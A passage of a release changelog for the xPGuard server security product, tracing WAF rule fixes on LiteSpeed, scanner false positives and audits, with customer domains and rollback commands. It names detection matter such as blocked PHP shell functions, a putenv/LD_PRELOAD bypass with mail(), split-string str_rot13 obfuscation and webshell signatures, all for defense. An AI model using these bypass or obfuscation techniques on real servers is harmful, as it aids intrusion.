  - 7700023 (password fields): not changed. Taking PHP injection out of a
    whole request because it has a field named "password" would let any
    request skip it by adding one. A password that reads like PHP code
    can be refused on LiteSpeed.
  - `TestCommentExclusionOnLiteSpeedWithCRS` (Apache with the field
    removals taken out, as LiteSpeed ignores them): with the LiteSpeed
    rendering a programming blog comment quoting SQL passes; with the
    Apache rendering it is refused (the case this fixes); scripts in a
    comment and SQL to another script are refused in both.
  - Apache sweep: only the two known failures; `TestWooReviewWithCRS`
    and `TestEditorOnListedAddressWithCRS` once "connection refused"
    (Apache not up in the sweep), each passed twice alone.
  - **Rollback**: `backup-0.24.19`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.19: probes for field exclusions and upload forms**
  (2026-10-31). The Joomla customer (joomlashares.com, business600)
  confirmed everything works after 0.24.18. Two open LiteSpeed questions
  get self-test probes; the fixes follow from their answers:
  - Ways `remove_target_range` and `remove_target_ids`
    (7700097-7700098): does `ctl:ruleRemoveTargetById` (range, single
    ids) work where `ruleRemoveTargetByTag` does not? If yes, write the
    field exclusions of `removeTagTargets` (7700014, 7700017, 7700019,
    7700023) by id as well.
  - Multipart probes (`self_test.multipart`, rules 7700875-7700879): an
    upload form (a text field and a small text file whose part has
    Content-Transfer-Encoding) is posted to /xpguard-crs-selftest/mp/
    <args|files|files_names|request_body>; each rule refuses it when its
    variable shows what was sent ("seen"). 7700879 takes 949110 and the
    soft block out for these paths and /mp/none is the control (refused
    = the answers are unreliable). Apache (CRS 4.30 and 4.18, every
    level): args, files, files_names seen, request_body not seen. The
    engine report lists an upload part Apache shows and the engine does
    not. If LiteSpeed shows none of the part headers, 922100/922120/
    922130 cannot be replaced by a rule and stay a gap (uploads are still
    scanned by 7700101).
  - Tests: `TestCRSSelfTestEveryLevel` (multipart seen on Apache),
    `TestEngineReportProbes`. Apache sweep: only the two known failures;
    `TestWooReviewWithCRS` again once "connection refused" (Apache not
    up), passed twice alone.
  - **Rollback**: `backup-0.24.18`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.18: exclusions work without removal by tag** (2026-10-31).
  First engine reports (0.24.17; business100, s1.cobuildhost and the
  other LiteSpeed servers alike): 12 CRS rules skipped, all for unknown
  variables. REQBODY_PROCESSOR: 901340 (covered: the content type policy
  refuses types CRS has no parser for), 920400 (no effect: needs
  tx.max_file_size), 920240 (no effect: PL2), 920539 (kept: see below).
  UNIQUE_ID: 901410 (no effect: sampling). MULTIPART_PART_HEADERS: 922100,
  922120, 922130 (protection gap: multipart header tricks; uploads still
  scanned by 7700101) and their helpers 922140/922150/922160. Lifts now
  pass on s1.cobuildhost and business100; score probes as before.
  - **920539 / 920540**: CRS switches 920540 (`\uXXXX` escapes) off for
    JSON because Apache's JSON parser decodes them. On LiteSpeed 920539
    is skipped and 920540 matched JSON posts (business100: /wp-json/wp/v2/
    posts and comments, score 10-15), so LiteSpeed puts the escapes in
    ARGS undecoded and 920540 is the only guard against escaped attacks
    there. Left on on purpose ("kept").
  - **Exclusions by family flag**: `removeTags()` (WordPress admin, admin-
    ajax, REST writes, customizer, app saves, cPanel mail setup) also sets
    every family flag; the families are now 930, 931, 932, 933, 934, 941,
    942, 943. The removal rules moved to 7700940 (bad reputation) and
    7700941-7700980 (0.24.17's 7700879-7700899 had no room). Tag and
    range removals stay for Apache. `TestExclusionsWithoutTagRemovalWithCRS`
    strips `ctl:ruleRemoveByTag`, `ruleRemoveTargetByTag` and id ranges
    from the rules (as LiteSpeed may ignore them): a logged-in editor's
    wp-admin and REST saves pass, the same content to another script is
    refused; fails without the flags (checked). Target removals
    (`removeTagTargets`: cookies of static files, comment fields,
    password fields, WooCommerce Store API) cannot be flags (they would
    take whole rules out) and still do nothing on LiteSpeed.
  - New self-test ways: `remove_range`, `remove_by_tag`, `family_flag`
    (7700094-7700096). If remove_range is refused on LiteSpeed, the
    whitelist's ranges do nothing there (stricter, not looser).
  - Engine report format 2: short rule text (variables and operator), one
    line per rule, `effect` (none, covered, gap, kept) with a note for the
    known CRS rules, summary counting gaps; an older report is rebuilt at
    once. Portal shows the effect as a badge.
  - Next: a LiteSpeed replacement for the multipart header checks (922100,
    922120, 922130) needs a variable LiteSpeed fills for multipart parts;
    probe REQUEST_BODY / FILES on a multipart post first.
  - Apache sweep (each test alone): only the two known failures
    (`TestExclusionsWithCRS` on 4.30, `TestCRSSelfTestEveryLevel` on
    4.18, both on 0.24.16 too); `TestWooReviewWithCRS` once "connection
    refused" (Apache not up), passed twice alone.
  - **Result on the fleet (0.24.18, business600 and business100):** ways
    `remove_range`, `remove_by_tag` and `family_flag` all pass. So
    LiteSpeed does honour ctl:ruleRemoveById ranges and
    ctl:ruleRemoveByTag (the old notes saying it ignores removal by tag
    were wrong; the whitelist's ranges work); only
    ctl:ruleRemoveTargetByTag does nothing (`remove_xss_tag`). The flags
    are a second safeguard. Still not working on LiteSpeed: the target
    removals of `removeTagTargets` (7700017 static-file cookies, 7700019
    comment fields, 7700023 password fields, 7700014 WooCommerce Store
    API PHP rules). Next: probe ctl:ruleRemoveTargetById on LiteSpeed and,
    if it works, write those exclusions by id range; and probe which
    variable LiteSpeed fills for multipart parts (922100/922120/922130).
  - **Rollback**: `backup-0.24.17`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.17: engine report; relaxations take rule families out**
  (2026-10-31).
  - **Engine report** (`engine.go`, `waf.status` → `status.engine`,
    portal: WAF Rule Sets » Rollout, "Engine check"). After each apply
    (log read at most every 10 minutes) the agent reads the newest
    configuration load in LiteSpeed's error log (lines within two minutes
    of the newest `[ModSecurity]` line): `unknown server variable`,
    `failed to parse a modsec variable`, `Rule not supported`, `Directive
    … not allowed in current context`. Each skipped rule is named with
    its id (the chain's first rule, found by variables and operator in
    the CRS files and ours, or in the file of the last `Processing config
    file` line), owner (OWASP CRS, xPGuard, other) and reason, with what
    it costs for the known ones (ARGS_COMBINED_SIZE → 920390 not
    enforced, FILES_COMBINED_SIZE → 920410, REQBODY_ERROR, XML…). The
    self-test's findings are added as "probe" issues: a refused way (with
    why), score probes refused at 30 or more, refused lifts. Kept in the
    store (`waf_engine_report`), so a load no longer in the log tail keeps
    its findings. Apache: no log reading (its config test refuses what it
    cannot read). Tests: `TestEngineReportFromLiteSpeedLog` (inert lines
    from LiteSpeed's documentation), `TestEngineReportProbes`
    (business600's and business700's self-test results),
    `TestEngineReportMapsRealCRS` (XG_CRS_DIR).
  - **Correction to 0.24.13/0.24.14**: LiteSpeed does fill ARGS_GET in
    phase 1 for GET requests (business600: 7700510 165,339 hits and
    7700303 329 in 24 hours, both phase-1 ARGS_GET rules). The probes only
    showed that a POST's query string is not seen in phase 1. So the
    phase-1 ARGS_GET rules (user enumeration, shop filters, cart spam,
    customizer, beacons) work; only relaxations for POSTs must read
    REQUEST_URI.
  - **Score on LiteSpeed**: Apache (business700) passes every score probe
    under 20; LiteSpeed (business600) refuses the WooCommerce test save at
    21 under threshold 20 and at 54 under 30 and 45 (passes from 60), the
    Joomla one at 39 under 20 and 30. A request that passes the first
    check is scored again higher (CJ: 13 → 39). Cause inside LiteSpeed's
    engine, not found. So no threshold is safe there.
  - **Relaxations by rule family** (`crsfamily.go`). The Joomla
    administrator save with the form token now also sets
    `tx.xg_no_lfi/rce/php/xss` (CRS 930, 932, 933, 941) and the
    WooCommerce REST write with API keys `tx.xg_no_xss` (941). Rules
    7700880-7700899 (phase 2, after the relaxations, before the CRS)
    take those families out of that request with
    `ctl:ruleRemoveById=<id>` per id (20 per rule), the ids read from the
    installed CRS release's files (a new release brings its ids). A rule
    that does not run scores nothing on any engine. 7700879 withdraws the
    flags for an address with a bad reputation (`&TX:xg_strict`). SQL
    injection (942) and the protocol rules still check; the Joomla
    threshold went from 60 to 30 (SQL injection with a token, 20 on
    Apache, was let through under 60 before). Whitelisted domains keep
    7700879-7700899. `TestAdminAreaSavesWithoutRuleRemoval`: a File
    Explorer save scoring 85 and a product write scoring 45+ pass with
    token/keys and are refused without; SQL injection with a token or
    keys refused. Fails without `familyRemoveSetup` (checked).
    `TestFamilyRemoveSetupRealCRS` (4.30 and 4.18).
  - **Self-test probes not gated**: the CAPTCHA gate (7700906 "not a
    browser") answered the Joomla lift probe on business600, so the lift
    always read "refused". Gate rules now skip `/xpguard-crs-selftest/`
    (no such page exists). `TestSiteAttackOnApache` checks it (fails
    without the change, checked).
  - Joomla customer: the "not fixed" ticket of 2026-10-31 lists saves of
    11:35-11:37 UTC, before 0.24.16 (12:30 UTC); none from that address
    after it. Ask for a retest after 0.24.17 and read only later lines.
  - Next: read the engine reports of the LiteSpeed servers; for each
    skipped CRS rule that matters, write an xPGuard replacement (direct
    deny, phase 2, variables LiteSpeed reads) with a test.
  - Apache sweep (each test alone, include removed between): CRS 4.30
    all pass except `TestExclusionsWithCRS` (fails on 0.24.16 too); CRS
    4.18 all pass except `TestCRSSelfTestEveryLevel` "probe without a
    way: HTTP 404" (4.18 scores the probe body lower; fails on 0.24.16
    too). A sweep run as one `go test` skips most Apache tests once an
    include is left behind: run them one by one.
  - **Rollback**: `backup-0.24.16`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.16: whitelisted domains keep the relaxations**
  (2026-10-31). The customer retried at 11:35-11:37 UTC (0.24.15): the
  .htaccess Maker and Global Configuration saves still refused at score
  10 (rule 949110). Cause: business600's `waf.whitelist_domains` lists
  joomlashare.ir/.net/.org, joomlashares.com, joomlatranslate.com and
  proshare.ir, and a whitelisted domain had `ctl:ruleRemoveById=
  7700003-7709999`: every xPGuard rule went, the relaxations among them,
  while the OWASP CRS still blocked. So no relaxation fix since 0.23.28
  ever reached these domains (on Apache either). Now
  `whiteDomainRemovals` takes out every xPGuard rule except
  `whiteDomainKeep`: the exclusions (7700010-7700029), the session,
  editor, admin-area, WHMCS, Joomla and WooCommerce API relaxations
  (with their +1000/+2000 variants), the session XSS cap, trusted
  marks, cPanel-off and the self-test probes. Blocking rules (content
  type, soft deny, CAPTCHA gates, 7700100+) still go.
  `TestWhitelistedDomainKeepsRelaxations` (unit + Apache): fails with
  the old removal (the token save refused), passes now.
  - Not fixed here: on LiteSpeed the score rises with the threshold.
    s1.cobuildhost.com ssshoesmaker.com (CJdropshipping, not business900
    as written under 0.24.9: a parallel-query mix-up): the same product
    POST scored 13 before and 39 at 11:49 UTC with the WooCommerce lift
    (30) in place; the self-test's XSS body 21 under threshold 20, 54
    under 30 and 45. Cause unknown (rules counted more than once?). Next:
    compare with how cPGuard runs CRS on LiteSpeed (no copying).
  - **Rollback**: `backup-0.24.15`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.15: probe lines in the WAF log** (2026-10-31).
  business600 (agent 0.24.13 at 10:03 UTC, 0.24.14 at 10:10 UTC; each
  result checked to come from that version by its new probes): `scores`
  refused for both test saves under every threshold, even 100, while the
  ways' XSS body passes under 10000. The customer's real saves scored 10
  on that server (08:20-08:28 UTC, the last ones; none since the
  updates, and no CJ request on business900 since). So something other
  than the score compared with the threshold refuses them, or the
  threshold is read differently; unknown, because self-test lines were
  dropped from the log. Now lines of /xpguard-crs-selftest/... probes are
  kept as category "selftest" (rule, message with the total score),
  never counted, banned, learned (learn.go) or in the monthly report;
  the XSS body has score probes too (7700870-7700874). Next: read the
  "selftest" rows on business600 (waf_events q "/score/") and decide from
  the refusing rule.
  - **Rollback**: `backup-0.24.14`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.14: score probes** (2026-10-31). business600 on
  0.24.13: lifts still refused. `ways`: cond_request_uri and
  cond_filename_end pass, cond_query_string and cond_args_get refused
  (LiteSpeed fills neither QUERY_STRING nor ARGS_GET). Every link of the
  WooCommerce and Joomla lifts now passes alone, so the likeliest cause
  left is the score: LiteSpeed has no libinjection and may score the test
  saves above 30 / 60. The self-test now posts both test saves under
  fixed thresholds 20, 30, 45, 60, 100 (rules 7700850-7700864,
  /xpguard-crs-selftest/score/<joomla|wc>_<t>) and reports
  `self_test.scores`. Next: if a body passes under its lift's threshold
  but the lift is refused, the chain is at fault; otherwise raise the
  thresholds for these authenticated saves on LiteSpeed.
  - **Rollback**: `backup-0.24.13`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.13: LiteSpeed reads no ARGS_GET** (2026-10-31).
  business600 `ways` on 0.24.12: cond_tx_lt, cond_tx_count and
  cond_args_names (phase 2) pass, so the "@lt" guard was not the cause
  (0.24.12 removed it anyway; harmless with the lowest-first order);
  cond_args_get (`ARGS_GET:k`) is refused: LiteSpeed's engine does not
  fill ARGS_GET. The WooCommerce API rule read the key from ARGS_GET; it
  now reads `REQUEST_URI` ([?&]consumer_key=ck_…). The Joomla rule's
  every link passes alone except its path test, `REQUEST_FILENAME "@rx
  …administrator/(?:index\.php)?$"` (probes used @beginsWith): probably
  the "$" anchor; it now tests REQUEST_URI up to the query. New probes:
  cond_filename_end, cond_query_string, cond_request_uri.
  - Open: 14 other uses of ARGS_GET in the WAF rules (customizer,
    theme colour CSS, beacons, central CAPTCHA …) are likely dead on
    LiteSpeed; move them to REQUEST_URI/QUERY_STRING once the probes say
    which is read.
  - **Rollback**: `backup-0.24.12`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.12: relaxations without the "@lt" guard** (2026-10-31).
  business600 (LiteSpeed) `self_test.ways` on 0.24.11: none 403;
  thr_single, thr_chain, thr_phase2, remove_949110, detection_only,
  allow "passes"; remove_xss_tag refused. So LiteSpeed does honour a
  chained rule setting the threshold. The one link every relaxation had
  and no passing probe had: `SecRule TX:inbound_anomaly_score_threshold
  "@lt N"` (raise only, never lower). It is gone from all of them (the
  setvar sits on the previous link), and the setups run lowest first
  (WooCommerce API 30, session 30, editor and admin area 100000, Joomla
  token 60 in phase 2, WHMCS app saves 100000 last), so a later one never
  lowers an earlier, higher one. Known cost: at level low (CRS 20,
  verified visitors 40) a session request now gets 30. New cond probes
  check each remaining link type on the engine: cond_tx_lt (the removed
  guard, to confirm), cond_tx_count (&TX:xg_strict), cond_args_get
  (ARGS_GET:k), cond_args_names (ARGS_NAMES, phase 2).
  `TestCustomerFalsePositivesWithCRS`: a Joomla save with the token and
  no same-site headers, or from another site, passes the WAF since 0.24.8
  (Joomla refuses a forged token); without the token it is refused.
  After the update read business600 `self_test.lifts` (both should pass)
  and `ways`.
  - **Rollback**: `backup-0.24.11`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.11: which relaxations LiteSpeed honours** (2026-10-31).
  0.24.10's self-test, same rules on both servers:
  business700 (Apache) `lifts` joomla_admin_save and
  woocommerce_api_write "passes"; business600 (LiteSpeed) both "refused
  (HTTP 403)". So on LiteSpeed's engine raising
  tx.inbound_anomaly_score_threshold from a chained rule does nothing:
  every threshold relaxation of xPGuard (session, editor, admin area,
  WHMCS, Joomla, WooCommerce API) may have been without effect on the
  LiteSpeed servers (most of the fleet). The self-test now also posts the
  same weak attack to /xpguard-crs-selftest/mech/<way>, each relaxed in
  one way by rules 7700080-7700086 (`mechProbes`): thr_single (one
  SecRule setting the threshold), thr_chain, thr_phase2, remove_949110
  (ctl:ruleRemoveById), remove_xss_tag (ctl:ruleRemoveTargetByTag),
  detection_only (ctl:ruleEngine), allow; "none" is the control
  (403 at levels normal and strict). Results in waf.status
  `self_test.ways`. Next: read business600's `ways` and move the
  relaxations to a way LiteSpeed honours.
  - **Rollback**: `backup-0.24.10`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.10: duplicate WAF rule ids** (2026-10-31). 0.24.9's
  WooCommerce API rule used 7700065, which the soft block's IPDB marks
  (`IDSoftStrictIPDB`+i: 7700064-7700066) already use, and 0.24.8's Joomla
  rule used 7700063 (`IDMarkSuspect`+1, the CAPTCHA suspects). On
  business900 cPanel's Apache configuration check refused the rules
  ("Found another rule with the same id") and the portal setup stopped.
  LiteSpeed accepts duplicates and may keep only one of them, which can
  explain why the Joomla relaxation never applied on business600. Now
  `IDJoomlaAdmin` = 7700070 (+1000) and `IDWCRestKeys` = 7700072 (+1000,
  +2000); 7700070-7700099 were free. New Apache test
  `TestEveryRuleIDOnceOnApache` turns every feature on (soft block,
  CAPTCHA suspects, IPDB marks, trusted and country lists, CRS) and fails
  on a repeated id; it fails with 0.24.9's id. Lesson: derived ids (+i,
  +1, +1000, +5000) are not in a grep of the constants; run this test
  for every new rule id.
  - **Rollback**: `backup-0.24.9` has the duplicate ids; roll back to
    `backup-0.24.7` instead if needed.
- **Release 0.24.9: WAF relaxations checked on every server; WooCommerce
  API writes; JExtStore license address; CJdropshipping** (2026-10-31).
  - joomlash (business600, 0.24.8 installed): File Explorer (score 40),
    Global Configuration (10) and Admin Tools .htaccess Maker (10) still
    refused on 2026-10-31 08:20-08:28 UTC, so 7700063 (Joomla form token,
    phase 2) did not apply on LiteSpeed either, while it passes on Apache
    with CRS 4.18 and 4.30. The token is now read from ARGS_NAMES (the
    collection CRS itself reads) instead of ARGS_POST_NAMES. Not proven
    on LiteSpeed: the WAF self-test now posts what the relaxations are
    for (`liftChecks`: a Joomla admin save with a token, a WooCommerce API
    product write with keys) and reports `self_test.lifts` in waf.status
    ("passes" or "refused (HTTP 403)"). Read it on business600 after the
    update before changing anything else.
  - WooCommerce REST API writes with the shop's API keys
    (`wcRestKeysSetup`, 7700072/7701072/7702072 since 0.24.10: consumer_key, OAuth
    consumer key, Basic authentication; POST/PUT/PATCH/DELETE to
    wc/v1-3) are refused from score 30. ssshoesmaker.com (business900):
    CJdropshipping's product listing refused as XSS (941100, 941160,
    920250; score 13-15, 18 times); server1 bestofpk.com's products/batch
    sync (932370, 15) the same way. Without keys, keys on another route,
    and an attack with keys are still refused.
  - Trusted services: `cjdropshipping` (vendor group: firewall, IPDB, bans
    and the WAF's bot rules never block it) with the three addresses CJ's
    support gave (47.254.74.208, 47.88.4.204, 47.254.34.239). They were
    on no list; the CRS was what refused them.
  - Scanner: JExtStore's extensions (JSitemap Pro AjaxserverModel.php,
    JComments, GDPR … zips in jdownloads) build their license and update
    address with str_rot13 spelled in pieces ('str_' . 'ro' . 't' . '13'
    on 'uggc' . '://' . 'fgberwrkgrafvbaf' . '.bet'). `splitDecodesURLs`:
    no SplitFunctionName when the file has no eval/assert and every call
    of the assembled decoder (str_rot13, base64_decode) takes constant
    strings that decode to a web address and is not called itself. Read
    in full (95 KB, MCP paging): vendor code, clean.
  - Open: Akeeba Kickstart restore.php (330 KB, FileDropper) not read in
    full yet. The customer asks to exclude the whole jdownloads folder:
    not done (owner's decision; it holds extension packages the site
    hands to its visitors).
  - Tests: Apache `TestAdminAreaSavesWithoutRuleRemoval` (WooCommerce
    cases), `TestCRSSelfTestEveryLevel` (lifts), CRS 4.18 and 4.30;
    `TestFleetJExtStoreLicenseAddress` (fails on 0.24.8).
  - Setup script: on business900 (portal host, LiteSpeed) the update
    stopped at "Apache mod_proxy_http is not available" after the portal
    had already restarted on the new code: `httpd -M` listed no modules
    there. mod_proxy_http is now found by its EasyApache package or module
    file first.
  - **Rollback**: `backup-0.24.8`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.8: Joomla admin saves on LiteSpeed, Joomla page cache**
  (2026-10-31). Customer joomlash (business600: joomlashare.ir/.net/.org,
  joomlashares.com, fajoomla.ir, joomlatranslate.com/.ir, proshare.ir;
  behind Cloudflare).
  - WAF: after 0.23.32 the customer's own administrator saves were still
    refused (2026-10-27/28, address 64.204.164.x, not on any list): Admin
    Tools' .htaccess Maker (932260 + 932160, score 10), Global
    Configuration (941100 + 941160, 10), File Explorer (30), jDownloads
    (25), RSForm (10). Neither the admin-area lift nor the session lift
    (threshold 30) applied, though both should have: on this LiteSpeed
    engine a header condition (Sec-Fetch-Site or Cookie) does not match.
    Not proven (no request headers in the log). New `joomlaAdminSetup`
    (7700063, phase 2): a POST to /administrator/ (index.php) with
    Joomla's form token (a field named with 32 hex characters) is refused
    from score 60 on (`joomlaAdminThreshold`); on an address with a bad
    reputation 30 (7701063). No header needed. The same body without the
    token, a token-shaped field on the front end or in another admin
    file, and an attack tool's request (score 60+) are still refused. The
    sites get daily SQL injection (com_phocacart) and secret-file probes:
    the WAF stays on for them.
  - Scanner: Joomla page cache files (administrator/cache/page/*.php:
    `<?php die("Access Denied"); ?>#x#` and the saved page, code samples
    and all) were quarantined as `PHP.Suspicious.EncodedPayload` again and
    again. `inertPHP` now reads die/exit with a plain string (no `$`, no
    backslash) or `?>` as stopping at once, not a phar (`__HALT_COMPILER`),
    and such a file is not judged by its text (analyze, Match); hash, ClamAV
    and LMD bytes still apply.
  - Portal MCP: `get_finding_content` takes `offset` and pages a file in
    40,000-character parts (`content_next`). JSitemap Pro's
    AjaxserverModel.php (95 KB, `SplitFunctionName`, AI 60 % "clean") and
    Akeeba Kickstart's restore.php (330 KB, `FileDropper`) still flag on
    0.24.5 and could not be read past the first 40-60 KB: read them in
    full after this update before any restore or engine change. Both come
    from "Pro" packages on a site that shares commercial extensions
    (nulled packages often carry backdoors). The customer's own restores
    (cPanel plugin) do not clear content for the server (by design), so
    their files came back to quarantine a minute later.
  - Tests: Apache `TestAdminAreaSavesWithoutRuleRemoval` (new cases),
    `TestFleetJoomlaPageCache` (fails on 0.24.7), server `pages a long
    file content`.
  - **Rollback**: `backup-0.24.7`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.7: server dashboard opens at once** (2026-10-31). A
  server not opened for a while took 10 s and more: `dashboard.get`
  counted whole tables (millions of WAF events) on every open, on the
  agent's only database connection (2M events: 7.4 s). Now the agent keeps
  the answer per period (`dashcache.go`): an open gets the kept one at
  once, one older than a minute is counted again in the background, and
  the 30-day view is counted every 10 minutes (first at 2 minutes after
  start), so even a first open shows numbers at most minutes old. The
  all-time totals come from the server card's counts (two fewer passes).
  The answer carries `updated_at`; the page shows "Updated ... ago" and,
  when it got old counts, asks again after 10 s (up to 3 times).
  Tests: `TestDashboardKeptAndRefreshed`, `TestDashboardUpdatedAt`.
  - **Rollback**: `backup-0.24.6`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.6: false positives of the full scans of 2026-10-30**
  (all servers; reviewed while the scans ran).
  - `Htaccess.Hacked.SearchCloaking` (0.24.2) took Softaculous's "Enable bot
    protection" block for cloaking: Baiduspider among AhrefsBot, SemrushBot,
    MJ12bot... sent to http://no.access/; root .htaccess files were cleaned
    (bot block removed). Now a user-agent list with three or more bad-bot or
    scraper names is a blocklist, and targets that go nowhere (no.access,
    localhost, 127.0.0.1) are blocks. business300 deversco's four restored.
  - `PHP.Webshell.Uploader` (0.24.2) on Chamilo's upload.document.php:
    `move_uploaded_file_collection_into_directory(` read as
    move_uploaded_file and the sent name used elsewhere. Now a real
    move_uploaded_file() whose destination is built from the sent name
    (directly or through variables) is needed.
  - Older rules: `PHP.Backdoor.EvalInput` on assert(is_string($v)) of
    request data (OpenTelemetry, php-saml: a type check runs no code; an
    eval inside it is still read); `PHP.Backdoor.CommandInjection` on a
    method named exec (Afterlogic DAV) and exec('whoami') (Yii debug);
    `PHP.Backdoor.FileDropper` on a canvas image from a data URI (Chamilo
    badges; not when the written path comes from the request) and on a
    debug log of cookies (Retina Images; not when the file then includes a
    data file or a variable).
  - Real and kept: ClickFix kit files (server100 ftech), hidden payloads,
    fake-plugin campaign zips, Telegram phishing pages, kit .htaccess locks
    in fake wp-includes folders and in plugin data folders
    (ecommupscale: the kit overwrote WooCommerce wc-logs, CF7 and JetBackup
    deny files; those folders need their deny back), sci-calc.php (eval of
    a typed expression: vulnerable code, left flagged).
  Tests: `TestFleetLibrariesOfFullScan` (fails on 0.24.5), cloaking
  look-alikes in `TestFleetHtaccessCloaking`.
  - **Rollback**: `backup-0.24.5`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.5: review of parts 1-4** (2026-10-30). The owner asked
  for parts 1-4 and the system around them to be checked again for
  mistakes and overlaps. Found and fixed:
  - The database scan marked every detected row of a site gone before
    finding them again, also the integrity watch's rows (only the plugin
    watch's were kept): each DB scan re-notified every modified plugin.
    `markDBGone` keeps both watches' rows.
  - The "DB infected" count (portal) and a site's `db_issues` counted the
    admin, plugin and integrity watch rows as infections; they now count
    infections only (the rows stay listed).
  - wordpress.org not answering: the plugin watch would call every plugin
    unknown (three or more plugins and none with a release is a failed
    lookup: skipped, earlier rows kept), and the integrity watch would mark
    earlier rows cleaned (kept unless the release has no sums, 404).
  - The login CAPTCHA for hosting networks ignored the whitelisted
    countries (ignored_countries, the owner's PK), which the rest of the
    central CAPTCHA treats as a full whitelist: they are now dropped from
    the hosting list.
  - Checkout attempts (7700407) were counted in "logins in 24 h"; they
    still count toward the ban.
  Checked with no change needed: no WAF id, rule-list entry, scanner
  signature or audit check name used twice; the WooCommerce exclusion
  (7700014) removes PHP-injection rules only; 0.24.4 rules loaded and the
  WAF self-test passed on business500 and server1.
  Tests: `TestPluginIntegrity` (DB scan, wordpress.org down, counts),
  `TestPluginWatchLookupsFailed`, `TestWhitelistCountryDropsHostingNets`,
  checkout in the WAF log test.
  - **Rollback**: `backup-0.24.4`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.4: security plan part 4 - card testing and server
  checks** (2026-10-30; last part of the plan).
  - WAF 7700407 counts WooCommerce checkout POSTs (Store API
    `/wc/store[/vN]/checkout`, `?rest_route=`, `?wc-ajax=checkout`) like
    failed logins: card-testing bots reach the brute-force ban (10 in 10
    minutes by default), a shopper's order or two never does. The Store
    API exclusion (7700014) removes PHP-injection rules only, not this.
  - Audit `php`: a php.ini whose disable_functions lists none of exec,
    shell_exec, system, passthru, proc_open, popen (medium), or blocks them
    but leaves putenv (LD_PRELOAD bypass with mail(), low); the last
    disable_functions line counts.
  - Audit `isolation`: net.ipv4.tcp_syncookies off. Audit `realtime`:
    folders realtime protection cannot watch (inotify limit; the fleet
    sits near 999,000 watches) and lost-event counts, with the sysctl to
    raise.
  - Checked on the fleet after 0.24.3: all servers on 0.24.3; 7700406
    counted its first application-password guess (server100,
    /wp-json/wp/v2/users/me); 7700316 no hits.
  - Plan items not done (owner decision or larger work, see
    `docs/SECURITY_PLAN.md`): signed releases, per-plugin patch feed, IP
    classes and cookie-bound passes (I6/I7), per-site budgets and
    under-attack mode (M10), client fingerprints (M13), HTTP/2 abuse (M11),
    Web Bot Auth and Private Access Tokens (M12/M22), AI crawler budgets
    (I9), egress monitor (M14), 2FA (M17), DoS limit on by default (I10:
    owner's choice; only audited), skimmer and blockchain-loader families.
  Tests: `TestCheckoutTryRule`, `TestDisableFunctionsAndSyncookies`,
  `TestRealtimeCoverage`.
  - **Rollback**: `backup-0.24.3`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.3: security plan part 3 - answer new holes faster**
  (2026-10-30).
  - WAF 7700316 (watch until approved): `role`/`roles`/`user_role`/
    `new_role`/`default_role`/... = administrator outside WordPress's own
    user screens (user-new, user-edit, users, profile) and the core REST
    users route. No cookie exception (one is easily added).
  - Plugin integrity (`cms/integrity.go`, with the CMS core check): each
    wordpress.org plugin's PHP files against the release's SHA-256 sums
    (downloads.wordpress.org/plugin-checksums, cached per release);
    `WP.Plugin.ModifiedFiles` (category `integrity`) lists changed and
    added PHP files; cache/logs folders skipped; never cleaned.
  - Audit `kernel` (a newer kernel installed than running: reboot pending;
    low with KernelCare) and `isolation` (fs.protected_symlinks/hardlinks,
    CloudLinux SecureLinks sysctls off; /proc without hidepid when there is
    no CageFS). Read-only, no CVE build list invented.
  - WAF 7700406 counts REST requests with Basic authentication refused
    (401) as failed logins: application-password guessing reaches the
    brute-force ban.
  - Process lineage (`monitor`): a shell whose parent is lsphp/php-fpm/
    php-cgi/php running over 2 minutes, not a backup or build tool, is
    Suspicious (alert; killed only by the existing CPU rule).
  - Not done, owner or later: signed releases (the updater only checks a
    sha256 from the same portal; signing needs a key the owner keeps
    outside the repo), a patch feed per unpatched plugin (needs each
    exploit's request shape; portal patches 7703xxx stay the way),
    phpMyAdmin/Roundcube jails, card-skimmer and blockchain-loader script
    families.
  Tests: `TestAdminRoleArgRule`, `TestPluginIntegrity`,
  `TestKernelAndIsolation`, `TestAppPasswordLoginRule`, `TestShellFromPHP`.
  - **Rollback**: `backup-0.24.2`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.2: security plan part 2 - malware and persistence
  breadth** (2026-10-30).
